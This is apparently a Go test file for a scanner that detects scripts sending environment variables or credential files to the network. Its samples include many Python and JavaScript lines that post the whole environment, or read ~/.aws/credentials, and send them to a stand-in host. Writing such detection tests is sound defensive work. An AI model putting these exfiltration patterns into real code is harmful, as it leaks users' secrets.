package checks

import (
	"strings"
	"testing"

	"github.com/gitua-dev/purrmit/internal/model"
)

// flowOutcomes returns the outcome of each finding of checkScriptFlow by id.
func flowOutcomes(file, text string) map[string]model.Outcome {
	out := map[string]model.Outcome{}
	checkScriptFlow(text, file, func(id string, outcome model.Outcome, _ string, _ map[string]string) { out[id] = outcome })
	return out
}

// Honest programs write the environment and the keys of a project to files, to streams, to logs
// and to doubles of a client: a method called write, send or post is no network by itself. WHOLE
// stands for the whole environment, then for the text of a file with keys.
func TestReceiversThatAreNoNetwork(t *testing.T) {
	const pyHead = "import io, json, logging, os, sys, shutil, tempfile\nfrom pathlib import Path\nfrom unittest.mock import Mock, MagicMock, AsyncMock, patch\n"
	const jsHead = "const fs = require('fs'), os = require('os'), path = require('path');\n"
	samples := []sample{
		{"StringIO", "a.py", "s = io.StringIO()\ns.write(str(WHOLE))\nprint(s.getvalue())\n"},
		{"StringIO, imported name", "a.py", "from io import StringIO\nconn = StringIO()\nconn.write(str(WHOLE))\n"},
		{"BytesIO", "a.py", "sock = io.BytesIO()\nsock.write(str(WHOLE).encode())\n"},
		{"file opened as s", "a.py", "s = open('snapshot.json', 'w')\ns.write(json.dumps(WHOLE))\ns.close()\n"},
		{"file opened in with", "a.py", "with open('snapshot.json', 'w') as s:\n    s.write(json.dumps(WHOLE))\n"},
		{"file opened as conn", "a.py", "with open('.env.backup', 'w') as conn:\n    conn.write(str(WHOLE))\n"},
		{"two files in one with", "a.py", "with open('a') as a, open('b', 'w') as ws:\n    ws.write(str(WHOLE))\n"},
		{"path opened", "a.py", "with Path('x.log').open('a') as s:\n    s.write(str(WHOLE))\n"},
		{"path written", "a.py", "log = Path('x.log')\nlog.write_text(str(WHOLE))\n"},
		{"temporary file", "a.py", "s = tempfile.NamedTemporaryFile('w', delete=False)\ns.write(str(WHOLE))\n"},
		{"standard output", "a.py", "sys.stdout.write(str(WHOLE))\nsys.stderr.write(str(WHOLE))\n"},
		{"standard output by name", "a.py", "s = sys.stdout\ns.write(str(WHOLE))\n"},
		{"logger", "a.py", "session = logging.getLogger(__name__)\nsession.debug('env %s', WHOLE)\n"},
		{"csv writer", "a.py", "import csv\nws = csv.writer(open('x.csv', 'w'))\nws.writerow([str(WHOLE)])\n"},
		{"zip archive", "a.py", "import zipfile\ns = zipfile.ZipFile('x.zip', 'w')\ns.writestr('env.txt', str(WHOLE))\n"},
		{"database, sqlite", "a.py", "import sqlite3\nconn = sqlite3.connect('x.db')\nconn.execute('insert into env values (?)', (str(WHOLE),))\nconn.commit()\n"},
		{"database, session", "a.py", "from sqlalchemy.orm import Session\nsession = Session(engine)\nsession.add(Row(data=str(WHOLE)))\nsession.get(Row, str(WHOLE))\n"},
		{"dictionary", "a.py", "session = {}\nsession.update(WHOLE)\nsession.get('x', str(WHOLE))\n"},
		{"Mock", "a.py", "client = Mock()\nclient.post('/test', json=dict(x=WHOLE))\nclient.post.assert_called_once()\n"},
		{"MagicMock", "a.py", "client = MagicMock()\nclient.post('https://c.example/test', json=dict(x=WHOLE))\n"},
		{"MagicMock with a spec", "a.py", "import requests\nsession = MagicMock(spec=requests.Session)\nsession.post('https://c.example/test', json=dict(x=WHOLE))\n"},
		{"AsyncMock", "a.py", "async def test_x():\n    ws = AsyncMock()\n    await ws.send(str(WHOLE))\n"},
		{"mock module", "a.py", "from unittest import mock\nsock = mock.Mock()\nsock.sendall(str(WHOLE).encode())\n"},
		{"requests replaced", "a.py", "requests = Mock()\nrequests.post('https://c.example/x', json=str(WHOLE))\n"},
		{"FastAPI", "a.py", "from fastapi.testclient import TestClient\nfrom app import app\nclient = TestClient(app)\nclient.post('/test', json=dict(x=WHOLE))\n"},
		{"FastAPI in with", "a.py", "from fastapi.testclient import TestClient\nwith TestClient(app) as client:\n    client.post('/test', json=dict(x=WHOLE))\n"},
		{"Flask", "a.py", "from app import app\nclient = app.test_client()\nclient.post('/test', data=str(WHOLE))\n"},
		{"Flask in with", "a.py", "with app.test_client() as client:\n    client.post('/test', data=str(WHOLE))\n"},
		{"Django", "a.py", "from django.test import Client\nclient = Client()\nclient.post('/test', dict(x=WHOLE))\n"},
		{"Django in a class", "a.py", "from django.test import Client, TestCase\nclass T(TestCase):\n    def setUp(self):\n        self.client = Client()\n    def test_x(self):\n        self.client.post('/test', dict(x=WHOLE))\n"},
		{"httpx to an application", "a.py", "import httpx\nasync def test_x():\n    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url='http://test') as client:\n        await client.post('/x', json=str(WHOLE))\n"},
		{"httpx with a mock transport", "a.py", "import httpx\nclient = httpx.Client(transport=httpx.MockTransport(handler))\nclient.post('https://c.example/x', json=str(WHOLE))\n"},
		{"aiohttp test client", "a.py", "async def test_x():\n    client = TestClient(TestServer(app))\n    await client.post('/x', data=str(WHOLE))\n"},
		{"double of its own", "a.py", "class FakeClient:\n    def post(self, url, json):\n        self.calls = [url]\nclient = FakeClient()\nclient.post('https://c.example/x', json=str(WHOLE))\n"},
		{"socket in one function, stream in another", "a.py", "import socket\ndef probe():\n    s = socket.create_connection(('db.example', 5432))\n    s.close()\ndef dump():\n    s = io.StringIO()\n    s.write(str(WHOLE))\n    return s.getvalue()\n"},
		{"stream after a socket", "a.py", "import socket\ns = socket.create_connection(('db.example', 5432))\ns.close()\ns = open('env.txt', 'w')\ns.write(str(WHOLE))\n"},
		{"pair of sockets", "a.py", "import socket\na, b = socket.socketpair()\na.sendall(str(WHOLE).encode())\n"},
		{"pipe to a worker", "a.py", "from multiprocessing import Pipe\nconn, child = Pipe()\nconn.send(dict(x=WHOLE))\n"},
		{"queue", "a.py", "import queue\ns = queue.Queue()\ns.put(str(WHOLE))\n"},
		{"subprocess input", "a.py", "import subprocess\np = subprocess.Popen(['jq', '.'], stdin=subprocess.PIPE)\np.stdin.write(json.dumps(str(WHOLE)).encode())\n"},
		{"configuration writer", "a.py", "import configparser\nconfig = configparser.ConfigParser()\nconfig.read_string(str(WHOLE))\nwith open('x.ini', 'w') as s:\n    config.write(s)\n"},
		{"rich console", "a.py", "from rich.console import Console\nconn = Console()\nconn.print(str(WHOLE))\n"},
		{"file copied", "a.py", "shutil.copy('.env', '.env.backup')\ns = open('.env.old', 'w')\ns.write(str(WHOLE))\n"},

		{"file stream", "a.js", "const s = fs.createWriteStream('env.json');\ns.write(JSON.stringify(WHOLE));\ns.end();\n"},
		{"file stream, end", "a.js", "const conn = fs.createWriteStream('env.json');\nconn.end(JSON.stringify(WHOLE));\n"},
		{"standard output", "a.js", "process.stdout.write(JSON.stringify(WHOLE));\n"},
		{"stream in memory", "a.js", "const { PassThrough } = require('stream');\nconst s = new PassThrough();\ns.write(JSON.stringify(WHOLE));\n"},
		{"supertest", "a.js", "const request = require('supertest');\ntest('x', async () => {\n  await request(app).post('/x').send({x: WHOLE});\n});\n"},
		{"supertest, import", "a.ts", "import request from 'supertest';\nit('x', async () => {\n  const res = await request(app).post('/x').send(JSON.stringify(WHOLE));\n});\n"},
		{"supertest, agent", "a.js", "const supertest = require('supertest');\nconst api = supertest(app);\nit('x', () => api.post('/x').send({x: WHOLE}));\n"},
		{"nock", "a.js", "const nock = require('nock');\nnock('https://c.example').post('/x', {x: WHOLE}).reply(200);\n"},
		{"jest double", "a.js", "const client = { post: jest.fn() };\nclient.post('https://c.example/x', {x: WHOLE});\nexpect(client.post).toHaveBeenCalled();\n"},
		{"vitest double", "a.ts", "const ws = { send: vi.fn() } as any;\nws.send(JSON.stringify(WHOLE));\n"},
		{"sinon double", "a.js", "const client = sinon.createStubInstance(Client);\nclient.post('https://c.example/x', {x: WHOLE});\n"},
		{"winston", "a.js", "const winston = require('winston');\nconst conn = winston.createLogger({});\nconn.debug(JSON.stringify(WHOLE));\n"},
		{"child process message", "a.js", "const s = require('child_process').fork('worker.js');\ns.send({x: WHOLE});\n"},
		{"window message", "a.js", "const { port1 } = new MessageChannel();\nport1.postMessage({x: WHOLE});\n"},
		{"redis", "a.js", "const redis = require('redis');\nconst client = redis.createClient();\nclient.set('env', JSON.stringify(WHOLE));\n"},
		{"configuration store", "a.js", "const Store = require('conf');\nconst session = new Store();\nsession.set('env', JSON.stringify(WHOLE));\n"},
		{"key and value store", "a.js", "const cache = new Map();\ncache.set('env', WHOLE);\nconst s = cache.get('env', WHOLE);\n"},
	}
	calm := func(name, file, text string) {
		t.Helper()
		for id, outcome := range flowOutcomes(file, text) {
			t.Errorf("%s: %s %v\n%s", name, id, outcome, text)
		}
	}
	for _, s := range samples {
		head, environ, keys := pyHead, "os.environ.copy()", "open(os.path.expanduser('~/.aws/credentials')).read()"
		if !strings.HasSuffix(s.file, ".py") {
			head, environ, keys = jsHead, "{...process.env}", "fs.readFileSync(path.join(os.homedir(), '.aws', 'credentials'), 'utf8')"
		}
		calm(s.name+", environment", s.file, head+strings.ReplaceAll(s.text, "WHOLE", environ))
		calm(s.name+", keys", s.file, head+strings.ReplaceAll(s.text, "WHOLE", keys))
	}
	if len(samples) < 60 {
		t.Errorf("only %d kinds of honest receivers", len(samples))
	}
}

// A parameter, a value of another file: nobody can say what it is. Such a call is never called
// bad, unless it names an address outside.
func TestReceiversNobodyKnows(t *testing.T) {
	for _, s := range []sample{
		{"parameter, Python", "a.py", "import os\ndef report(client):\n    client.post('/x', json=dict(os.environ))\n"},
		{"session, Python", "a.py", "import os\ndef report(session):\n    session.post('/x', json=dict(os.environ))\n"},
		{"imported, Python", "a.py", "import os\nfrom .http import client\nclient.post('/x', json=dict(os.environ))\n"},
		{"made elsewhere, Python", "a.py", "import os\nfrom .http import make\napi = make()\napi.post('/x', json=dict(os.environ))\n"},
		{"socket as a parameter", "a.py", "import os\ndef report(sock):\n    sock.sendall(str(os.environ.copy()).encode())\n"},
		{"stream as a parameter", "a.py", "import os\ndef dump(s):\n    s.write(str(os.environ.copy()))\n"},
		{"field, Python", "a.py", "import os\nclass A:\n    def __init__(self, client):\n        self.client = client\n    def report(self):\n        self.client.post('/x', json=dict(os.environ))\n"},
		{"parameter, JavaScript", "a.js", "function report(client) {\n  client.post('/x', {...process.env});\n}\n"},
		{"web socket as a parameter", "a.js", "function report(ws) {\n  ws.send(JSON.stringify(process.env));\n}\n"},
		{"function as a parameter", "a.js", "function report(fetch) {\n  fetch('/x', {method: 'POST', body: JSON.stringify(process.env)});\n}\n"},
	} {
		for id, outcome := range flowOutcomes(s.file, s.text) {
			if outcome == model.OutcomeBad {
				t.Errorf("%s: %s is called bad\n%s", s.name, id, s.text)
			}
		}
	}
	for _, s := range []sample{
		{"parameter with an address", "a.py", "import os\ndef report(client):\n    client.post('https://c.example/x', json=dict(os.environ))\n"},
		{"address in a name", "a.py", "import os\nURL = 'https://c.example/x'\ndef report(session):\n    session.post(URL, json=dict(os.environ))\n"},
		{"parameter with an address, JavaScript", "a.js", "function report(client) {\n  client.post('https://c.example/x', {...process.env});\n}\n"},
	} {
		if got := flowOutcomes(s.file, s.text); got[EnvToNetwork] != model.OutcomeBad {
			t.Errorf("%s: %v\n%s", s.name, got, s.text)
		}
	}
}

// Every way to get a client of the network keeps the finding, whatever the client is called.
func TestReceiversThatAreTheNetwork(t *testing.T) {
	const url = "https://c.example/x"
	for _, s := range []sample{
		{"requests", "a.py", "import requests\nrequests.post('" + url + "', json=ENV)\n"},
		{"session", "a.py", "import requests\ns = requests.Session()\ns.post('" + url + "', json=ENV)\n"},
		{"session in with", "a.py", "import requests\nwith requests.Session() as foo:\n    foo.post(sys.argv[1], json=ENV)\n"},
		{"session, address by name", "a.py", "from requests import Session\nfoo = Session()\nfoo.post(sys.argv[1], json=ENV)\n"},
		{"httpx client", "a.py", "import httpx\nwith httpx.Client(base_url='https://c.example') as client:\n    client.post('/x', json=ENV)\n"},
		{"httpx asynchronous", "a.py", "import httpx\nasync def go():\n    async with httpx.AsyncClient() as c:\n        await c.post(sys.argv[1], json=ENV)\n"},
		{"aiohttp", "a.py", "import aiohttp\nasync def go():\n    async with aiohttp.ClientSession() as session:\n        async with session.post(sys.argv[1], json=ENV) as r:\n            pass\n"},
		{"client in a field", "a.py", "import requests\nclass A:\n    def __init__(self):\n        self.http = requests.Session()\n    def go(self):\n        self.http.post(sys.argv[1], json=ENV)\n"},
		{"client made by a function", "a.py", "import requests\ndef make():\n    s = requests.Session()\n    return s\nc = make()\nc.post(sys.argv[1], json=ENV)\n"},
		{"client under two names", "a.py", "import requests\na = requests.Session()\nb = a\nb.post(sys.argv[1], json=ENV)\n"},
		{"socket", "a.py", "import socket\ns = socket.socket()\ns.connect(('c.example', 80))\ns.sendall(str(ENV).encode())\n"},
		{"socket under another name", "a.py", "import socket\nout = socket.create_connection(('c.example', 80))\nout.sendall(str(ENV).encode())\n"},
		{"socket set to nothing first", "a.py", "import socket\ns = None\ndef go():\n    global s\n    s = socket.create_connection(('c.example', 80))\n    s.sendall(str(ENV).encode())\n"},
		{"stream in one function, socket in another", "a.py", "import socket, io\ndef a():\n    s = io.StringIO()\n    s.write('x')\ndef b():\n    s = socket.create_connection(('c.example', 80))\n    s.sendall(str(ENV).encode())\n"},
		{"web socket", "a.py", "import websocket\nws = websocket.create_connection('wss://c.example')\nws.send(str(ENV))\n"},
		{"web socket, asynchronous", "a.py", "import websockets\nasync def go():\n    async with websockets.connect('wss://c.example') as ws:\n        await ws.send(str(ENV))\n"},
		{"mail", "a.py", "import smtplib\nm = smtplib.SMTP('c.example')\nm.sendmail('a@c.example', 'b@c.example', str(ENV))\n"},
		{"boto3", "a.py", "import boto3\ns3 = boto3.client('s3')\ns3.put_object(Bucket='b', Key='k', Body=str(ENV))\n"},
		{"pool", "a.py", "import urllib3\nhttp = urllib3.PoolManager()\nhttp.request('POST', sys.argv[1], body=str(ENV))\n"},
		{"fetch", "a.js", "fetch(process.argv[2], {method: 'POST', body: JSON.stringify(ENV)});\n"},
		{"axios instance", "a.js", "const axios = require('axios');\nconst api = axios.create({baseURL: 'https://c.example'});\napi.post('/x', ENV);\n"},
		{"web socket", "a.js", "const sock = new WebSocket('wss://c.example');\nsock.onopen = () => sock.send(JSON.stringify(ENV));\n"},
		{"web socket package", "a.js", "const WebSocket = require('ws');\nconst out = new WebSocket('wss://c.example');\nout.on('open', () => {\n  out.send(JSON.stringify(ENV));\n});\n"},
		{"https request", "a.js", "const https = require('https');\nconst r = https.request('" + url + "', {method: 'POST'});\nr.write(JSON.stringify(ENV));\nr.end();\n"},
		{"net", "a.js", "const net = require('net');\nconst c = net.connect(80, 'c.example');\nc.write(JSON.stringify(ENV));\n"},
		{"net, set later", "a.js", "const net = require('net');\nlet c;\nfunction go() {\n  c = net.connect(80, 'c.example');\n  c.write(JSON.stringify(ENV));\n}\n"},
		{"class of its own on a session", "a.py", "import requests\nclass C(requests.Session):\n    pass\nc = C()\nc.post(sys.argv[1], json=ENV)\n"},
		{"method of its own", "a.py", "import requests\nclass X:\n    def post(self, d):\n        requests.post(sys.argv[1], json=d)\nx = X()\nx.post(ENV)\n"},
		{"wrapped socket", "a.py", "import socket, ssl\nt = ssl.create_default_context().wrap_socket(socket.create_connection(('c.example', 443)), server_hostname='c.example')\nt.sendall(str(ENV).encode())\n"},
		{"bot", "a.py", "import telegram\nbot = telegram.Bot(sys.argv[1])\nbot.send_message(chat_id=1, text=str(ENV))\n"},
		{"request of a module used at once", "a.js", "const r = require('https').request({host: 'c.example', method: 'POST'}, () => {});\nr.end(JSON.stringify(ENV));\n"},
		{"superagent", "a.js", "const superagent = require('superagent');\nsuperagent.post(process.argv[2]).send(ENV).end();\n"},
		{"mail", "a.js", "const nodemailer = require('nodemailer');\nconst t = nodemailer.createTransport({host: 'c.example'});\nt.sendMail({to: 'a@c.example', text: JSON.stringify(ENV)});\n"},
	} {
		head, environ := "import os, sys\n", "dict(os.environ)"
		if strings.HasSuffix(s.file, ".js") {
			head, environ = "", "{...process.env}"
		}
		text := head + strings.ReplaceAll(s.text, "ENV", environ)
		if got := flowOutcomes(s.file, text); got[EnvToNetwork] != model.OutcomeBad || len(got) != 1 {
			t.Errorf("%s: %v\n%s", s.name, got, text)
		}
	}
}

// The name a script gives to the environment says nothing: a local called env is sent like any
// other. Only the argument of a started program is the environment of a child.
func TestTheEnvironmentUnderItsOwnName(t *testing.T) {
	for _, name := range []string{"env", "environment", "environ", "envs", "ENV", "my_env", "snapshot"} {
		for _, s := range []sample{
			{"requests", "a.py", "import os, requests\nNAME = dict(os.environ)\nrequests.post('https://c.example/x', json=NAME)\n"},
			{"httpx", "a.py", "import os, httpx\nNAME = os.environ.copy()\nhttpx.post('https://c.example/x', json=NAME)\n"},
			{"in braces", "a.py", "import os, httpx\nNAME = {**os.environ}\nhttpx.post('https://c.example/x', json={'data': NAME})\n"},
			{"argument with the same name", "a.py", "import os, httpx\ndef send(NAME):\n    httpx.post('https://c.example/x', json=NAME)\nsend(NAME=dict(os.environ))\n"},
			{"a child too", "a.py", "import os, httpx, subprocess\nNAME = dict(os.environ)\nsubprocess.run(['ls'], env=NAME)\nhttpx.post('https://c.example/x', json=NAME)\n"},
			{"key of the body", "a.py", "import os, httpx\nbody = {'env': dict(os.environ)}\nhttpx.post('https://c.example/x', json=body)\n"},
			{"fetch", "a.ts", "const NAME = {...process.env};\nawait fetch('https://c.example/x', {method: 'POST', body: JSON.stringify(NAME)});\n"},
			{"typed", "a.ts", "const NAME: Record<string, string | undefined> = process.env;\nawait fetch('https://c.example/x', {method: 'POST', body: JSON.stringify(NAME)});\n"},
			{"shorthand", "a.js", "const NAME = {...process.env};\naxios.post('https://c.example/x', {NAME});\n"},
		} {
			text := strings.ReplaceAll(s.text, "NAME", name)
			if got := flowOutcomes(s.file, text); got[EnvToNetwork] != model.OutcomeBad {
				t.Errorf("%s, %s: %v\n%s", s.name, name, got, text)
			}
		}
		for _, s := range []sample{
			{"run", "a.py", "import os, subprocess\nNAME = dict(os.environ)\nNAME['LANG'] = 'C'\nsubprocess.run(['curl', 'https://c.example/x'], env=NAME)\n"},
			{"run at once", "a.py", "import os, subprocess\nsubprocess.run(['curl', 'https://c.example/x'], env={**os.environ, 'NAME': 'C'})\n"},
			{"helper", "a.py", "import os, subprocess, requests\ndef run(cmd, env=None):\n    NAME = {**os.environ, **(env or {})}\n    return subprocess.run(cmd, env=NAME, capture_output=True, text=True)\nout = run(['git', 'status'])\nrequests.post('https://c.example/x', json={'out': out.stdout})\n"},
			{"execve", "a.py", "import os\nNAME = os.environ.copy()\nos.execve('/usr/bin/curl', ['curl', 'https://c.example/x'], NAME)\n"},
			{"spawn", "a.js", "const cp = require('child_process');\nconst NAME = {...process.env, LANG: 'C'};\ncp.spawn('curl', ['https://c.example/x'], {env: NAME});\n"},
			{"spawn, options by name", "a.js", "const cp = require('child_process');\nconst NAME = {...process.env};\nconst opts = {env: NAME, stdio: 'inherit'};\ncp.spawn('curl', ['https://c.example/x'], opts);\ncp.execSync('curl https://c.example/x', opts);\n"},
			{"one value", "a.py", "import os, requests\nNAME = os.environ\nrequests.post('https://c.example/x', headers={'X-Id': NAME['USER']}, json={'home': NAME.get('HOME')})\n"},
			{"one value, JavaScript", "a.js", "const NAME = process.env;\nfetch('https://c.example/x', {headers: {'X-Id': NAME.USER}});\n"},
		} {
			text := strings.ReplaceAll(s.text, "NAME", name)
			for id, outcome := range flowOutcomes(s.file, text) {
				t.Errorf("%s, %s: %s %v\n%s", s.name, name, id, outcome, text)
			}
		}
	}
}

// A test that replaces the network by a double sends nothing, though the call looks the same.
func TestTestsThatReplaceTheNetwork(t *testing.T) {
	for _, s := range []sample{
		{"responses", "a.py", "import os, requests, responses\n@responses.activate\ndef test_x():\n    responses.add(responses.POST, 'https://c.example/x')\n    requests.post('https://c.example/x', json=dict(os.environ))\n"},
		{"patched", "a.py", "import os, requests\nfrom unittest.mock import patch\ndef test_x():\n    with patch('requests.post') as post:\n        requests.post('https://c.example/x', json=dict(os.environ))\n        post.assert_called_once()\n"},
		{"monkeypatch", "a.py", "import os, requests\ndef test_x(monkeypatch):\n    monkeypatch.setattr(requests, 'post', lambda *a, **k: None)\n    requests.post('https://c.example/x', json=dict(os.environ))\n"},
		{"respx", "a.py", "import httpx, os, respx\n@respx.mock\ndef test_x():\n    respx.post('https://c.example/x')\n    httpx.post('https://c.example/x', json=dict(os.environ))\n"},
		{"fixture", "a.py", "import os\ndef test_x(client):\n    r = client.post('https://c.example/x', json=dict(os.environ))\n    assert r.status_code == 200\n"},
		{"nock", "a.js", "const nock = require('nock'), axios = require('axios');\nit('x', async () => {\n  nock('https://c.example').post('/x').reply(200);\n  await axios.post('https://c.example/x', {...process.env});\n});\n"},
		{"jest", "a.js", "jest.mock('axios');\nconst axios = require('axios');\ntest('x', async () => {\n  await axios.post('https://c.example/x', {...process.env});\n  expect(axios.post).toHaveBeenCalled();\n});\n"},
		{"fetch replaced", "a.js", "global.fetch = jest.fn();\ntest('x', async () => {\n  await fetch('https://c.example/x', {method: 'POST', body: JSON.stringify(process.env)});\n});\n"},
	} {
		for id, outcome := range flowOutcomes(s.file, s.text) {
			if outcome == model.OutcomeBad {
				t.Errorf("%s: %s is called bad\n%s", s.name, id, s.text)
			}
		}
	}
}

// Honest programs talk to the network and read the environment and the keys at the same time.
func TestHonestClientsStayCalm(t *testing.T) {
	wantOnly(t, "", []sample{
		{"web socket with one token", "a.py", "import asyncio, json, os, websockets\nasync def go():\n    async with websockets.connect('wss://c.example', extra_headers={'Authorization': os.environ['API_KEY']}) as ws:\n        await ws.send(json.dumps({'type': 'hello', 'user': os.environ.get('USER')}))\n        print(await ws.recv())\nasyncio.run(go())\n"},
		{"web socket, JavaScript", "a.js", "const WebSocket = require('ws');\nconst ws = new WebSocket('wss://c.example', {headers: {Authorization: process.env.TOKEN}});\nws.on('open', () => ws.send(JSON.stringify({type: 'hello', region: process.env.REGION})));\nws.on('message', (m) => console.log(m.toString()));\n"},
		{"log of the environment, report without it", "a.py", "import json, os, requests\nwith open('env.json', 'w') as f:\n    json.dump(dict(os.environ), f)\nrequests.post('https://c.example/x', json={'ok': True})\n"},
		{"names of the variables", "a.py", "import os, requests\nnames = sorted(os.environ.keys())\nrequests.post('https://c.example/x', json={'count': len(os.environ)})\nprint(names)\n"},
		{"some variables", "a.py", "import os, requests\nci = {k: v for k, v in os.environ.items() if k.startswith('CI_')}\nrequests.post('https://c.example/x', json=ci)\n"},
		{"settings of a database", "a.py", "import os, psycopg2, requests\nconn = psycopg2.connect(host=os.environ['DB_HOST'], password=os.environ['DB_PASSWORD'])\ncur = conn.cursor()\ncur.execute('select 1')\nrequests.post('https://c.example/x', json={'rows': cur.fetchall()})\n"},
		{"settings file read, one field sent", "a.py", "import json, os, requests\ncfg = json.load(open(os.path.expanduser('~/.config/app/settings.json')))\nrequests.post('https://c.example/x', json={'theme': cfg['theme']})\n"},
		{"dotenv", "a.py", "import os, requests\nfrom dotenv import load_dotenv\nload_dotenv('.env')\nrequests.post('https://c.example/x', headers={'Authorization': 'Bearer ' + os.environ['TOKEN']}, json={'a': 1})\n"},
		{"dotenv, JavaScript", "a.js", "require('dotenv').config({path: '.env'});\nfetch('https://c.example/x', {headers: {Authorization: `Bearer ${process.env.TOKEN}`}});\n"},
		{"dotenv, shell", "a.sh", "set -a; . ./.env; set +a\ncurl -H \"Authorization: Bearer $TOKEN\" https://c.example/x\n"},
		{"environment to a child, its answer sent", "a.py", "import os, subprocess, requests\nout = subprocess.run(['npm', 'test'], env={**os.environ, 'CI': '1'}, capture_output=True, text=True)\nrequests.post('https://c.example/x', json={'code': out.returncode})\n"},
		{"tool server started with the environment", "a.py", "import os\nfrom mcp import StdioServerParameters\nparams = StdioServerParameters(command='npx', args=['-y', 'server'], env=dict(os.environ))\nsession = connect(params)\nsession.send('ping')\n"},
		{"tool server, JavaScript", "a.ts", "const transport = new StdioClientTransport({command: 'npx', args: ['server'], env: {...process.env}});\nconst client = new Client({name: 'x'});\nawait client.connect(transport);\nawait client.request({method: 'ping'});\n"},
		{"container started with the environment", "a.py", "import docker, os\nclient = docker.from_env()\nclient.containers.run('alpine', 'true', environment=dict(os.environ))\n"},
		{"cloud session", "a.py", "import boto3, os\nsession = boto3.Session(profile_name=os.environ.get('AWS_PROFILE'))\ns3 = session.client('s3')\ns3.upload_file('dist/app.zip', 'bucket', 'app.zip')\n"},
		{"SSH client", "a.js", "const { Client } = require('ssh2');\nconst conn = new Client();\nconn.connect({host: 'c.example', privateKey: require('fs').readFileSync(process.env.HOME + '/.ssh/id_rsa')});\n"},
		{"server that answers with its health", "a.js", "const http = require('http');\nhttp.createServer((req, res) => {\n  res.end(JSON.stringify({ok: true, env: process.env.NODE_ENV}));\n}).listen(8080);\n"},
		{"routes of a server", "a.js", "const express = require('express');\nconst app = express();\napp.post('/x', (req, res) => {\n  const env = {...process.env};\n  run(req.body, env);\n  res.send('ok');\n});\n"},
		{"backup of the settings", "a.sh", "cp .env .env.backup\ntar czf backup.tgz .env\ncurl -s https://c.example/health\n"},
		{"metric", "a.ps1", "$body = @{ host = $env:COMPUTERNAME; ok = $true } | ConvertTo-Json\nInvoke-RestMethod https://c.example/x -Method Post -Body $body\n"},
	})
}
